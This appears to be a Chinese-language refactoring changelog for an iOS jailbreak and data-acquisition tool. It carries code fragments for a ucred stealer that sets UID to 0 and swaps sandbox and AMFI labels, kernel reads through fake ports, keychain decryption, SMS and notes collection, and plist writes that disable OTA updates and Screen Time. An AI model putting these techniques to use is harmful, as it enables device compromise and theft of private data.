> 回滚用）两处收口。① 新增 `struct UcredIdOffsetGetter { uint32_t (kernel::IOffsetProvider::*get)() const; };`
> + `kUcredIdOffsetGetters[4]`（字段序 `UcredUID / UcredRUID / UcredSVUID / UcredGID`，与第 43 轮
> `kUcredIdFields[4]` 字段序一致）+ `ReadUcredIdRaw(km, offsets, ucred, io[4])` /
> `WriteUcredIdRaw(km, offsets, ucred, in[4])`（4 项循环 `km->Read<uint32_t>(ucred + (offsets->*get)())` /
> `km->Write<uint32_t>(...)`，不判 `ucred==0`，顺序与旧直调一致），把旧路径 `BackupUcred`（4 行读 → `ids[0..3]`
> 回写 orig_uid_/orig_ruid_/orig_svuid_/orig_gid_）/ `RestoreUcred`（4 行写）/ `PatchUID`（4 行写 0）收口。
> ② 新增 `struct UcredLabelOffsetGetter` + `kUcredLabelOffsetGetters[2]`（`LabelSandbox / LabelAMFI`，与第 46 轮
> `kUcredLabelFields[2]` 序一致）+ `ReadLabelRaw` / `WriteLabelRaw`（2 项 `uint64_t`），把旧路径 `BackupLabel`
> （2 行读 → `labels[0..1]` 回写 + `label_backed_ = true`）/ `PatchLabel` / `RestoreLabel`（2 行写）收口。
> 全文件 `km->Read/Write<uint32_t|uint64_t>(ucred …)` 直调清零（`proc` / `proc_ro` / `UcredGroups` 旧路径照原）。
> 更新 `tests/test_ucred_stealer_accessor.py`（9 条旧直调断言改为 helper 断言，167 → 169）；新增
> `tests/test_ucred_stealer_raw_paths.py`（95 断言：两偏移表形态与字段序 == accessor 表 + 4 helper 形态 +
> 6 个函数旧路径逐项 + 反向断言直调清零 + 计数 + Linux 探针抽两表与 4 helper 原文配 `kernel::IKernelMemory` /
> `kernel::IOffsetProvider` 最小 stub 真编译真跑：读/写地址序 UcredUID→GID 4 项与 LabelSandbox→AMFI 2 项、
> 值回读、zeros 场景、ucred==0 仍照读 4 次）。权限语义与对外协议输出不变。
>
> 第 61 轮（实现收口，不改协议输出）：`src/acquisition/KeychainServer.cpp` 三组收口。
> ① 表清单：新增 `static const char* const kKeychainTables[] = {"genp", "inet", "cert", "keys", nullptr};`
> （匿名命名空间、`kKeychainBlobV8` 枚举之后），`ExportKeychainToXML` 与 `GetKeychainDbItemsCount` 两处
> 局部 `const char* tables[] = {"genp","inet","cert","keys",nullptr};` 改为遍历 `kKeychainTables`。
> ② 版本查询：新增 `static bool QueryKeychainVersionValue(sqlite3* db, const char* sql, int* out_ver)`
> （`if (!db || !sql || !out_ver) return false;` → `sqlite3_prepare_v2` → `if (sqlite3_step(stmt) ==
> SQLITE_ROW) { *out_ver = sqlite3_column_int(stmt, 0); found = true; }` → 单出口 `sqlite3_finalize(stmt);`
> → `return found;`）与 `static KeychainVersion KeychainVersionFromValue(int ver)`（`<=3 → kKeychainV3`、
> `<=9 → kKeychainV9`、其余 `kKeychainV11`）；`GetKeychainDBVersion` 两段「prepare → step → column_int →
> finalize → 三档映射」改为 `QueryKeychainVersionValue(db, "SELECT value FROM tversion WHERE key='version';", &ver)`
> 与回退 `QueryKeychainVersionValue(db, "SELECT version FROM tversion;", &ver)`，命中即
> `return KeychainVersionFromValue(ver)`，末尾 `return kKeychainV11;`；函数体内 `sqlite3_prepare_v2` /
> `sqlite3_step` / `sqlite3_finalize` / `sqlite3_column_int` / `ver <= 3` / `ver <= 9` 清零。
> ③ 固定布局解析：新增 `struct BlobFixedLayout { uint32_t keyclass; const uint8_t* wrapped_key;
> size_t wrapped_len; const uint8_t* iv; const uint8_t* tag; const uint8_t* ciphertext; size_t ciphertext_len; };`
> + `static void LayoutAfterWrappedKey(wrapped_key, wrapped_len, data, len, BlobFixedLayout* out)`
> （`out->iv = wrapped_key + wrapped_len; out->tag = out->iv + 16; out->ciphertext = out->tag + 16;
> out->ciphertext_len = 0; if (out->ciphertext <= data + len) out->ciphertext_len = (size_t)((data + len) -
> out->ciphertext);`，`keyclass` 置 0 不透传）+ `static bool ParseFixedBlobLayout(const uint8_t* data,
> size_t len, BlobFixedLayout* out)`（`if (!data || !out || len < 88) return false;` → `keyclass` 取
> `data[8..11]` 大端 → `wrapped_len` 取 `data[12..15]` 大端 → `if (wrapped_len == 0 || wrapped_len > 64)
> return false;` → `LayoutAfterWrappedKey(data + 16, wrapped_len, data, len, out);` → `out->keyclass =
> keyclass; return true;`）；`DecryptBlobV5Plus` 三处改写：v7/8 无 ciphertext NSData 回退 →
> `LayoutAfterWrappedKey(wrapped_key, wrapped_len, data, len, &tail)`（取 tail.iv/tag/ciphertext/
> ciphertext_len，keyclass/wrapped_key 不动）；v7/8 bplist 解析失败回退 → `ParseFixedBlobLayout` 成功才逐项赋值；
> v5/6 固定布局段 → `if (!ParseFixedBlobLayout(data, len, &fixed)) return "";` + 逐项赋值。函数体内
> `data[8] << 24` / `data[12] << 24` / `iv = wrapped_key + wrapped_len;` / `iv = data + 16 + wrapped_len;` /
> `tag = iv + 16;` / `ciphertext = tag + 16;` 清零；v7 有 ciphertext 分支（`iv = v7.ciphertext - 32;` /
> `tag = v7.ciphertext - 16;`）与 `if (!wrapped_key || ciphertext_len == 0) return "";` 照原。
> 新增 `tests/test_keychain_server_refactor.py`（87 断言：表清单形态与 2 处使用 + 局部 tables[] 清零 +
> 版本 helper 形态与 GetKeychainDBVersion 改写/反向断言 + BlobFixedLayout 7 字段序 + 两布局 helper 形态 +
> DecryptBlobV5Plus 三处改写与旧写法清零 + 全文件 `LayoutAfterWrappedKey(`/`ParseFixedBlobLayout(`/
> `QueryKeychainVersionValue(`/`KeychainVersionFromValue(` 各计 3 + 位置在构造函数之前 + Linux 探针抽
> struct/4 个 helper 原文配 sqlite3 最小 stub 真编译真跑：布局指针偏移/len=87&88 边界/wrapped_len=0&65&64
> 边界/keyclass 大端 0x01020304/ciphertext 越界置 0/版本三档 7 例/QueryKeychainVersionValue 三分支
> （prepare 失败不写 out 不 finalize、无行 finalize 1 次、有行写 out 且 finalize 1 次）+ 空指针守卫）。
> 解密语义与对外协议输出不变。
>
> 第 62 轮（实现收口，不改协议输出）：`src/kernel/XpfPatchfinder.cpp` 解析循环收口。
> 新增匿名命名空间（文件内链接）`static int ResolveNamesInto(XpfPatchfinder& pf, void* dict,
> const char* const* names, int count, uint64_t* out_values, bool* out_ok, const char* tag)`：
> 体内 `int resolved = 0; for (int i = 0; i < count; i++) { const char* name = names[i];
> if (!name) continue; uint64_t v = 0; if (pf.ResolveItem(dict, name, &v)) { out_values[i] = v;
> out_ok[i] = true; resolved++; } } printf("[*] XpfPatchfinder: %s → %d/%d\n", tag, resolved, count);
> return resolved;`（不做 memset，清零留在调用点）。`ResolveOffsetSet` 由「19 项循环体」改为「空指针守卫
> + 两条 `memset(..., kXpfFieldCount)` + `return ResolveNamesInto(*this, dict, kOffsetItemNames,
> (int)kXpfFieldCount, out_values, out_ok, "resolve_offset_set");`」；`ResolveGlobals` 由「14 项循环体」
> 改为同形，实参 `kGlobalItemNames` / `(int)kXpfGlobalCount` / `"resolve_globals"`。两函数体内 `for (int i`、
> `ResolveItem(dict`、`resolved`、`printf` 均已清零；`ResolveItem` 成员定义位置不变（helper 在其后、
> 两个调用点之前），全文件 `pf.ResolveItem(dict, name, &v)` 1 处、`ResolveNamesInto(` 计 3（1 定义 + 2 调用）。
> 新增 `tests/test_xpf_patchfinder_refactor.py`（53 断言：helper 签名与 11 条体形态 + 两调用点守卫/memset/
> 转调实参逐项 + 反向断言旧循环体清零 + 表定义与枚举存在 + 计数与位置序 ResolveItem < ResolveNamesInto <
> ResolveOffsetSet < ResolveGlobals + Linux 探针抽 helper 原文配最小 `XpfPatchfinder` stub（只认 kernel*
> 前缀）真编译真跑：6 项混合表（命中 3、ResolveItem 调 5 次、nullptr 项 skip 不调、未命中项 out 不动）、
> count=0、全 nullptr 表、全命中 2/2、dict 透传、printf 输出 `resolve_offset_set → 3/6` 与
> `resolve_globals → 2/2`）。解析语义与对外协议输出不变。
>
> 第 63 轮（实现收口，不改协议输出）：`src/exploit/TimeWasteExploit.cpp` 两个 IOKit 服务初始化收口。
> 新增匿名命名空间（文件内链接）`static bool tw_open_service(io_service_t service, mach_port_t* client)`：
> 体内 `if (service == IO_OBJECT_NULL) return false;` → `kern_return_t kr = IOServiceOpen(service,
> mach_task_self(), 0, client);` → `IOObjectRelease(service);` → `return kr == KERN_SUCCESS;`（总是释放
> service 引用，不判 `client` 是否为空）。`tw_init_iosurface` 由「匹配 IOSurfaceRoot → 判空 → IOServiceOpen →
> IOObjectRelease → 返回」改为「`io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault,
> IOServiceMatching("IOSurfaceRoot"));` + `return tw_open_service(service, &g_iosurface_userclient);`」；
> `tw_init_ioaccelerator` 保留 AGXAccelerator 回退匹配（`if (service == IO_OBJECT_NULL) service =
> IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAccelerator"));`）后
> `return tw_open_service(service, &g_ioaccelerator_userclient);`。两函数体内 `IOServiceOpen(` /
> `IOObjectRelease(` / `kern_return_t kr` 清零；全文件 `IOServiceOpen(` 计 1（helper 内行 116）、
> `IOObjectRelease(` 计 1（行 117）、`tw_open_service(` 计 3（行 113 定义 + 行 124 / 135 调用）。
> 新增 `tests/test_timewaste_open_service.py`（34 断言：helper 6 条体形态 + open 在 release 之前的次序断言 +
> 两 init 正向与反向断言 + 计数 1/1/3 + 位置序 `g_iosurface_userclient` < `tw_open_service` <
> `tw_init_iosurface` < `tw_init_ioaccelerator`；Linux 探针抽 helper 原文配 IOKit 最小 stub（key 宏
> `IO_OBJECT_NULL 0` / `KERN_SUCCESS 0` / `mach_task_self()` 返回 0x100 / `IOServiceOpen` / `IOObjectRelease`
> 记序表）真编译真跑：service==IO_OBJECT_NULL 不 open 不 release 且 client 不被改 / 正常成功实参 0x777,0x100,0
> 且 client 写 0x4242 且序 open→release / open 失败仍 release 1 次且序同 / client=nullptr 仍 true 且 release
> / 连续两次 open 2 release 2 序 1,2,1,2）。IOKit 打开与句柄语义不变，对外协议输出不变。
>
> 第 64 轮（实现收口，不改协议输出）：`src/acquisition/FilesystemServer.cpp` 三处 archive_entry 填充收口。
> 新增匿名命名空间（文件内链接）`static struct archive_entry* MakeArchiveEntry(const std::string& path,
> struct stat* st, mode_t filetype)`：体内 `archive_entry_new()` → `archive_entry_set_pathname(entry,
> path.c_str())` → `archive_entry_set_filetype(entry, filetype)` → `archive_entry_set_perm(entry,
> st->st_mode & 07777)` → `archive_entry_set_mtime(entry, st->st_mtime, 0)` → `return entry;`
> （不写 uid/gid/size/atime/ctime/symlink）；`static void SetArchiveOwnership(struct archive_entry* entry,
> struct stat* st)`：`archive_entry_set_uid(entry, st->st_uid)` + `archive_entry_set_gid(entry, st->st_gid)`。
> 三处改写：`WriteFileToArchive` → `MakeArchiveEntry(path, st, AE_IFREG)` + 保留 `set_size` +
> `SetArchiveOwnership(entry, st)` + 保留 `set_atime`/`set_ctime`；`WriteDirectoryHeader` →
> `MakeArchiveEntry(path, st, AE_IFDIR)` + `SetArchiveOwnership(entry, st)`；`WriteSymlinkHeader` →
> `MakeArchiveEntry(path, st, AE_IFLNK)` + 保留 `set_symlink(entry, target)`（不调 SetArchiveOwnership）。
> 三函数体内 `archive_entry_new(` / `set_pathname(` / `set_filetype(` / `set_perm(` / `set_mtime(`（以及
> file/dir 两处的 `set_uid(` / `set_gid(`）清零；全文件 `archive_entry_new(` 计 1、`set_pathname(` 计 1、
> `MakeArchiveEntry(` 计 4（1 定义 + 3 调用）、`SetArchiveOwnership(` 计 3（1 定义 + 2 调用）。新增
> `tests/test_filesystem_server_archive_entry.py`（71 断言：两 helper 体形态 + 反向断言 + 三调用点正向/反向 +
> 13 项计数 + 位置序 `MakeArchiveEntry` < `SetArchiveOwnership` < `WriteFileToArchive` <
> `WriteDirectoryHeader` < `WriteSymlinkHeader`；Linux 探针抽两 helper 原文配 libarchive 最小 stub
> （`archive_entry` 结构 + `archive_entry_new`/`set_pathname`/`set_filetype`/`set_perm`/`set_mtime`/`set_uid`/
> `set_gid`/`archive_entry_free` 记序表）真编译真跑：AE_IFREG/AE_IFDIR/AE_IFLNK 三类 filetype、perm 掩码
> `0100644 & 07777` 与 `0xFFFF → 07777`、uid/gid 只在 SetArchiveOwnership 里写、symlink 路径 uid/gid 保持 0、
> 调用序 new → pathname → filetype → perm → mtime、uid → gid、连续两次 new 2 free 2 字段独立）。
> 归档条目字段集合不变，对外协议输出不变。
>
> 第 65 轮（实现收口，不改协议输出）：`src/acquisition/DataCollector.cpp` 两处「主查询失败回退」收口。
> 新增匿名命名空间（文件内链接）`static CollectionResult SqliteToXmlWithFallback(const char* dbPath,
> const char* primarySql, const std::vector<std::string>& primaryCols, const char* fallbackSql,
> const std::vector<std::string>& fallbackCols, const std::string& rootTag, const std::string& rowTag)`：
> 体内 `CollectionResult r = SqliteToXml(dbPath, primarySql, rootTag, rowTag, primaryCols);
> if (r.ok) return r; return SqliteToXml(dbPath, fallbackSql, rootTag, rowTag, fallbackCols);`。
> 两处改写：`CollectMemo` 由「`SqliteToXml(path, ZNOTE 语句, "notes", "note", {id,title,snippet,modified})`
> → `if (r.ok) return r;` → `SqliteToXml(path, ZNOTEBODY 语句, "notes", "note", {id,title,snippet})` 并
> `return r2;`」改为单次 `return SqliteToXmlWithFallback(path, 主语句, 主列, 回退语句, 回退列, "notes",
> "note");`；`CollectSMS` 同形（主语句 message 6 列 / 回退语句 LEFT JOIN handle 5 列 / `"messages"`,
> `"message"`）。两函数体内 `SqliteToXml(` 直调与 `CollectionResult r2` 清零；全文件 `SqliteToXml(` 计 3
> （1 定义 + helper 内 2 次）、`SqliteToXmlWithFallback(` 计 3（1 定义 + 2 调用）。新增
> `tests/test_data_collector_fallback.py`（36 断言：helper 体 6 条形态与次序 + CollectMemo/CollectSMS
> 各 8 条正向/反向（SQL 片段、主/回退列、rootTag/rowTag、SqliteToXml( 直调清零）+ 计数 3/3 + 位置序
> `SqliteToXml` < `SqliteToXmlWithFallback` < `CollectMemo` < `CollectSMS`；Linux 探针抽 helper 原文配
> `CollectionResult` / `SqliteToXml` 最小 stub（记录 4 次调用的 dbPath/sql/root/row/cols 并返回可配置 ok）
> 真编译真跑：主成功（只调 1 次、参数逐项、返回主 content/records）、主失败回退成功（调 2 次、第 2 次
> sql/cols 为回退项、root/row/db 与主相同）、两次都失败（调 2 次、返回回退 error）、主成功不跑回退、
> 主 4 列 / 回退 2 列各自独立透传）。XML 采集输出与对外协议输出不变。
>
> 第 66 轮（实现收口，不改协议输出）：`src/exploit/SockPortStrategy.cpp` 两处 `mach_vm_read_overwrite` 收口。
> 新增匿名命名空间（文件内链接）`static bool ReadVmBytes(mach_port_t port, uint64_t addr, void* out,
> size_t size)`：体内 `mach_vm_size_t out_size = 0;` → `kern_return_t kr = mach_vm_read_overwrite(port,
> (mach_vm_address_t)addr, (mach_vm_size_t)size, (mach_vm_address_t)out, &out_size);` →
> `return kr == KERN_SUCCESS && out_size == size;`。两处改写：`CreateFakePort` 循环内「`mach_vm_size_t
> out_size = 0; kern_return_t kr = mach_vm_read_overwrite(ports[i], kernel_addr, 8, (mach_vm_address_t)test,
> &out_size); if (kr == KERN_SUCCESS && out_size == 8) {`」改为「`uint8_t test[8] = {0}; if (ReadVmBytes(
> ports[i], kernel_addr, test, 8)) {`」（保留 val 读取验证与 `> 0xffff000000000000ULL` 判断）；`ReadViaFakePort`
> 保留 `if (fakeport_ == MACH_PORT_NULL) return false;` 后改为 `return ReadVmBytes(fakeport_, addr, buf,
> len);`。两函数体内 `mach_vm_read_overwrite(` / `mach_vm_size_t` / `kern_return_t` 清零；全文件
> `mach_vm_read_overwrite(` 计 1（helper 内）、`ReadVmBytes(` 计 3（1 定义 + 2 调用）、`mach_vm_size_t
> out_size` 计 1。新增 `tests/test_sockport_read_vm_bytes.py`（34 断言：helper 体 8 条形态 + CreateFakePort /
> ReadViaFakePort 正向与反向断言 + 计数 1/3/1 + 位置序 `build_fake_port` < `ReadVmBytes` < `CreateFakePort`
> < `ReadViaFakePort`；Linux 探针抽 helper 原文配 mach 最小 stub（`mach_port_t` / `mach_vm_address_t` /
> `mach_vm_size_t` / `kern_return_t` / `KERN_SUCCESS 0` / 记账版 `mach_vm_read_overwrite`）真编译真跑：
> 成功读满（实参 port/addr/size/out 指针逐项 + 数据落缓冲 + true）/ kr 失败（out_size 满也 false）/
> 短读 out_size==7 → false / 超读 out_size==9 → false / size==0 且 out_size==0 → true / out_size 未写时
> 初值 0 != 8 → false / 连续两次实参各自独立）。内核读取语义不变，对外协议输出不变。
>
> 第 67 轮（实现收口，不改协议输出）：`src/permissions/WalletKeychainExtractor.mm` 三处 plist 头尾拼接收口。
> 新增 `static std::string BuildPlistXml(const std::string& body)`（文件内链接，位于 `WritePlist` 之后）：
> 体内 `static const char kHead[]` = `<?xml version="1.0" encoding="UTF-8"?>\n` + `<!DOCTYPE plist PUBLIC
> "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n` + `<plist version="1.0">\n<dict>\n`，
> `static const char kTail[] = "</dict>\n</plist>\n";`，`return std::string(kHead) + body + kTail;`。
> 三处改写：`DisableOTA()`（3 个 OTA key → `/private/var/db/com.apple.xpc.launchd/disabled.plist`）、
> `DisableScreenTime()`（ScreenTimeEnabled / RestrictionsEnabled → `com.apple.ScreenTimeAgent.plist`）、
> `PatchMobileGestalt(model)`（`ArtworkDeviceProductDescription` 后用 `+ model +` 运行期拼接 + `UpdateAllowed`
> → `com.apple.MobileGestalt.plist`）均改为 `return WritePlist(path, BuildPlistXml("…body…"));`，三函数体内
> `std::string xml` / `<?xml version` / `<!DOCTYPE plist` / `<plist version=` / `</dict>` 清零。全文件
> `<plist version=` 计 1、`<!DOCTYPE plist` 计 1、`</dict>` 计 1、`BuildPlistXml(` 计 4（1 定义 + 3 调用）、
> `WritePlist(path,` 计 3。新增 `tests/test_wallet_extractor_plist.py`（73 断言：helper 形态（kHead 四段字面量 /
> kTail / 拼接式 / 无 IO）+ 三调用点正向与反向 + 计数 + 位置序 `WritePlist` < `BuildPlistXml` < `DisableOTA` <
> `DisableScreenTime` < `PatchMobileGestalt`；Linux 探针抽 helper 原文（从原文 src 抽，避开 `strip_comments`
> 剥 `//Apple//` 与 `http://` 的坑）真编译真跑：空 body / OTA 3 key / ScreenTime 2 key / MobileGestalt 含运行期
> model（换 model 输出随之变）/ head 精确形态（DOCTYPE 与 DTD 行完整）/ 多次调用纯函数性）。plist 文件内容
> 逐字节不变，对外协议输出不变。
>
> 第 68 轮（实现收口，不改协议输出）：`src/permissions/WalletKeychainExtractor.mm` 两处 base64 编码循环收口。
> 新增 `static std::string Base64Encode(const uint8_t* d, size_t len)`（文件内链接，位于 `#endif` 之后、
> `SafeText` 之前）：体内 `static const char* b64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";`
> + `std::string out; out.reserve(((len + 2) / 3) * 4);` + `for (size_t i = 0; i < len; i += 3) { size_t n = len - i;
> uint32_t v = (uint32_t)d[i] << 16; if (n > 1) v |= (uint32_t)d[i + 1] << 8; if (n > 2) v |= d[i + 2];` +
> 4 条 `out += b64[…]`（第 3/4 位在 n≤1 / n≤2 时填 `'='`）+ `return out;`。两处改写：
> `SafeText` 非可打印分支 `static const char* b64 … for (size_t i = 0; i < s.size(); i += 3) { … } return out;`
> → `return Base64Encode((const uint8_t*)s.data(), s.size());`（可打印分支 `printable` / 5 个 XML 实体转义 /
> `out.reserve(s.size())` 原样保留）；`ExtractWithHandle` 循环内 `static const char* b64 … out.reserve(((blen + 2) / 3) * 4);
> for (int i = 0; i < blen; i += 3) { … } row.data = out;` → `row.data = Base64Encode((const uint8_t*)blob,
> (size_t)blen);`（`if (blob && blen > 0)` 守卫原样保留）。两函数体内 `b64` / `b64[` / `(v >> 18)` / `uint32_t v`
> 清零。全文件 `Base64Encode(` 计 3（1 定义 + 2 调用）、b64 表字面量计 1、`b64[` 计 4、`(v >> 18)` 计 1、
> `out.reserve(((len + 2) / 3) * 4);` 计 1、`std::string out;` 计 2（helper + SafeText 可打印分支）。新增
> `tests/test_wallet_extractor_base64.py`（62 断言：helper 形态（b64 表 / reserve / size_t 循环 / 三次移位 /
> 两条 `'='` 填充 / 无 IO）+ SafeText 与 ExtractWithHandle 正向与反向 + 计数 + 位置序 `Base64Encode` < `SafeText`
> < `BuildWalletSQL` < `ExtractWithHandle`；Linux 探针抽 helper 原文真编译真跑：RFC 4648 已知向量
> （"" / "f" / "fo" / "foo" / "foob" / "fooba" / "foobar" / "M" / "Ma" / "Man"）/ 控制字符 `\x01\x02` / 高字节
> 0x00 0x01 0xFF 0xFF 0xFE 0x00 / `nullptr,0` / 256 字节全字节串（长度 344、首 4 字 AAEC、末 4 字 /w==）/
> 48 个 'A' → QUFB×16 / 长度模 3 的三条填充分支 / 多次调用一致）。base64 输出逐字节不变，对外协议输出不变。
>
> 第 69 轮（实现收口，不改协议输出）：`src/kernel/VersionSupport.cpp` 三处 sysctl 字符串读取收口。
> 新增 `static bool SysctlString(const char* name, char* buf, size_t cap)`（匿名 namespace 内、`kEmptyStr` 之后）：
> 体内 `#if defined(__APPLE__)` 下 `if (name && buf && cap > 1) { size_t size = cap - 1;
> if (sysctlbyname(name, buf, &size, nullptr, 0) == 0) return true; }`，`#else` 分支 `(void)name; (void)buf;
> (void)cap;`，末尾 `return false;`。三处改写：`CurrentVersionString()` 的
> `size_t size = sizeof(buf) - 1; if (sysctlbyname("kern.osproductversion", buf, &size, nullptr, 0) == 0 && buf[0]) { return buf; }`
> → `if (SysctlString("kern.osproductversion", buf, sizeof(buf)) && buf[0]) { return buf; }`（`int major` /
> `sysctlbyname("kern.osrelease", &major, &sz, nullptr, 0) == 0 && major > 0` / `snprintf(buf, sizeof(buf), "%d.0", major)`
> 兜底原样保留）；`CurrentBuildString()` → `if (SysctlString("kern.osversion", buf, sizeof(buf))) { return buf; }`；
> `CurrentDeviceString()` → `if (SysctlString("hw.machine", buf, sizeof(buf))) { return buf; }`。三函数体内
> `size_t size = sizeof(buf) - 1;` 清零。全文件 `sysctlbyname(` 计 3（helper + osrelease 兜底 + `CurrentIsArm64e`
> 的 `hw.cpusubtype`）、`SysctlString(` 计 4（1 定义 + 3 调用）、`size_t size = sizeof(buf) - 1;` 计 0、
> `static char buf[64] = {0};` 计 3、`return kEmptyStr;` 计 3。`CurrentIsArm64e()`（int 型 sysctl，非字符串）
> 未动。新增 `tests/test_version_support_sysctl.py`（41 断言：helper 形态（判空与 `cap > 1` / `cap - 1` /
> 四实参调用 / 三参 `(void)` / `__APPLE__` 条件编译）+ 三 getter 正向与反向 + `CurrentIsArm64e` 未动 +
> 计数 + 位置序 `kEmptyStr` < `SysctlString` < `} // namespace` < … < `CurrentVersionString` < `CurrentBuildString`
> < `CurrentDeviceString` < `CurrentIsArm64e`；Linux 探针抽 helper 与三 getter 原文 + `#define __APPLE__ 1` +
> `sysctlbyname` 最小 stub 真编译真跑：空串走 `kern.osrelease` 兜底 → `"23.0"` / 正常 `"17.3.1"` /
> `osproductversion` 失败 + 兜底 → `"21.0"` / 两级全失败 → `kEmptyStr` / Build `"21E219"` 与失败 / Device
> `"iPhone15,2"` 与失败 / `oldlenp` 初值 == `cap - 1`（64 → 63，6 → 5 且截断为 `"17.3."`）/
> `cap<=1`、`name==nullptr`、`buf==nullptr` 一律不调 `sysctlbyname` 且返回 false / 连续两次独立）。sysctl 读取结果
> 逐字节不变，对外协议输出不变。
>
> 第 70 轮（实现收口，不改协议输出）：`src/kernel/VersionSupport.cpp` 两处 nullptr 结尾数组计数收口。
> 新增 `static int CountStrings(const char* const* arr)`（匿名 namespace 内、`SysctlString` 之后）：体内
> `int n = 0; while (arr[n]) n++; return n;`。两处改写：`SupportedDevices(int* count)` 的
> `if (count) { int n = 0; while (kSupportedDevices[n]) n++; *count = n; }` →
> `if (count) *count = CountStrings(kSupportedDevices);`；`BuildsForVersion(version, count)` 命中分支的
> `if (count) { int n = 0; while (kBuildTable[i].builds[n]) n++; *count = n; }` →
> `if (count) *count = CountStrings(kBuildTable[i].builds);`（`*count = 0` 预置、`version` 判空、
> `return kBuildTable[i].builds;` 原样保留）。`Catalog(int* count)` 的 `while (kCatalog[n].flavor) n++;` 结构不同
> （`FlavorChoice` 结构体数组，字段 `flavor` 作结尾哨兵）未动。全文件 `CountStrings(` 计 3（1 定义 + 2 调用）、
> `while (kSupportedDevices[n]) n++;` 计 0、`while (kBuildTable[i].builds[n]) n++;` 计 0、
> `while (kCatalog[n].flavor) n++;` 计 1。新增 `tests/test_version_support_count.py`（31 断言：helper 形态 +
> 两处调用点正向 + 反向（`while (` 清零）+ `Catalog` 未动 + 计数 + 位置序 `CountStrings` < `} // namespace` <
> `SupportedDevices` < `BuildsForVersion` < `Catalog`；C++ 探针直接 `g++` 编译整个 `VersionSupport.cpp` +
> 探针 main（Linux 可整文件编）：`SupportedDevices(&n)` → 45 且第 46 项 nullptr、前 45 项非空、首尾抽查
> `iPhone12,1` / `iPad14,11`、`count==nullptr` 不崩；`BuildsForVersion` 10 个版本计数逐项对表（26.0.1 → 3 /
> 17.3.1 → 4 / 16.3.1·16.5.1·16.6.1 → 3 / 15.4.1 → 3 / 15.1.1·15.7.3·15.7.6·15.8.6 → 1）且末项 nullptr、
> 26.0.1 三个 build 内容抽查 / 未知版本与 `version==nullptr` → nullptr 且 `*count == 0` / `count==nullptr` 不崩 /
> `BuildSupported` 6 条 / `Catalog(&n)` → 5 项与 priority 100..60）。计数与返回值逐字节不变，对外协议输出不变。

> 第 71 轮（实现收口，不改协议输出）：`src/permissions/SecuritydFirstPath.cpp` 两处 SpringBoard RC 未就绪计划收口。
> 新增文件内 `static SecuritydCopyPlan SbRcNotReadyPlan()`（`make_plan` 定义之后、`PlanForVersion` 之前）：体内
> `return make_plan(SecuritydPhase::kSpringBoardRc, SecuritydBlock::kSbRcNotReady, "securityd copy skipped: SpringBoard RemoteCall not ready", 2399);`
> （样本行号 :2399，与 `include/permissions/SecuritydFirstPath.h` 注释所引原串一致）。两处改写：
> ① `if (beh.minimal_helper_only)` 分支（iOS 18 / 26）内 `if (!st.sb_rc_ready) { return make_plan(… kSpringBoardRc … 2399); }`
> → `if (!st.sb_rc_ready) { return SbRcNotReadyPlan(); }`（前置 `if (!st.helper_failed)` 与后续
> `kSecuritydAttach :2774` 原样保留）；② `if (beh.securityd_first)` 分支（iOS 17）内同形调用 →
> `return SbRcNotReadyPlan();`（后续 `kSecuritydAttach :2773` 原样保留）。全文件 `make_plan(` 计 13（1 定义 + 1 helper +
> 11 调用）、`SbRcNotReadyPlan` 计 3（1 定义 + 2 调用）、样本原串计 1、`2399` 代码内计 1、
> `SecuritydPhase::kSpringBoardRc` 计 2（helper + `PhaseName` case）、`SecuritydBlock::kSbRcNotReady` 计 2
> （helper + `BlockName` case）。新增 `tests/test_securityd_sbrc_plan.py`（33 断言：helper 形态（make_plan 1 处 /
> return 1 处 / 原串 + 2399 在体内）+ 两处调用点在各自分支块且顺序为 `helper_failed` → `sb_rc_ready` →
> `kSecuritydAttach`（iOS 18）与 `sb_rc_ready` → `kSecuritydAttach`（iOS 17）+ 计数与位置序
> `make_plan` 定义 < `SbRcNotReadyPlan` < `PlanForVersion`；C++ 探针直接 `g++` 编译 `SecuritydFirstPath.cpp` +
> `VersionSupport.cpp` + 探针 main：iOS 18 `"18.4"` / iOS 26 `"26.0.1"` helper_failed=false → `kIos18HelperFirst :2206`、
> helper_failed=true && !sb_rc_ready → `kSpringBoardRc`/`kSbRcNotReady :2399`、helper_failed && sb_rc_ready →
> `kSecuritydAttach :2774`；iOS 17 `"17.3.1"` !sb_rc_ready → `kSpringBoardRc`/`kSbRcNotReady :2399`、sb_rc_ready →
> `kSecuritydAttach :2773`，且 iOS 17 与 iOS 18(helper_failed) 两条路径返回同一 `reason` 指针；iOS 16/15/nullptr/空串
> 不看 sb_rc_ready → `kLegacyInProcess :2138`；前置阻塞（exploit / v_Data / keychainRemoteSkip / poisoned /
> succeeded / prepare / max attach）优先于版本分支且行号 2393/2755/2400/2401/2391/2392/2398 各自不变；
> `PhaseName(kSpringBoardRc)=="springboard-rc"`、`BlockName(kSbRcNotReady)=="sb-rc-not-ready"`）。判定结果逐字段不变，对外协议输出不变。

> 第 72 轮（实现收口，不改协议输出）：`src/lock/DHLockHeartbeat.m` 两处 helper 收口。
> ① 心跳 POST 请求构造：`sendHeartbeatWithCompletion:` 里的 `NSMutableURLRequest* req = [NSMutableURLRequest requestWithURL:self.apiURL]; req.HTTPMethod = @"POST"; req.HTTPBody = data; [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];` 与 `sendHeartbeatToURL:body:completion:` 里同形四行（仅 URL 表达式不同）→ 文件内 `static NSMutableURLRequest* DHLockJSONPostRequest(NSURL* url, NSData* body)`（置于私有 `@interface DHLockHeartbeatDelegate (DHLockHeartbeatPrivate)` 前置声明之后、`@implementation` 之前），两处调用改为 `DHLockJSONPostRequest(self.apiURL, data)` / `DHLockJSONPostRequest(url, data)`。
> ② 回调尾段：两处逐字同形的 `[s applyResponse:json]; DHLockDecision d = s.blocking ? DHLockDecisionBlock : DHLockDecisionAllow; if (completion) completion(d, json, nil);` → `static void DHLockApplyJSONAndComplete(DHLockHeartbeatDelegate* s, NSDictionary* json, void (^completion)(DHLockDecision, NSDictionary*, NSError*))`，两处调用改为 `DHLockApplyJSONAndComplete(s, json, completion);`（主站回调的 `backupURL` 回退、`code != 200` 校验，备用回调的 `json` 类型校验均原样保留）。
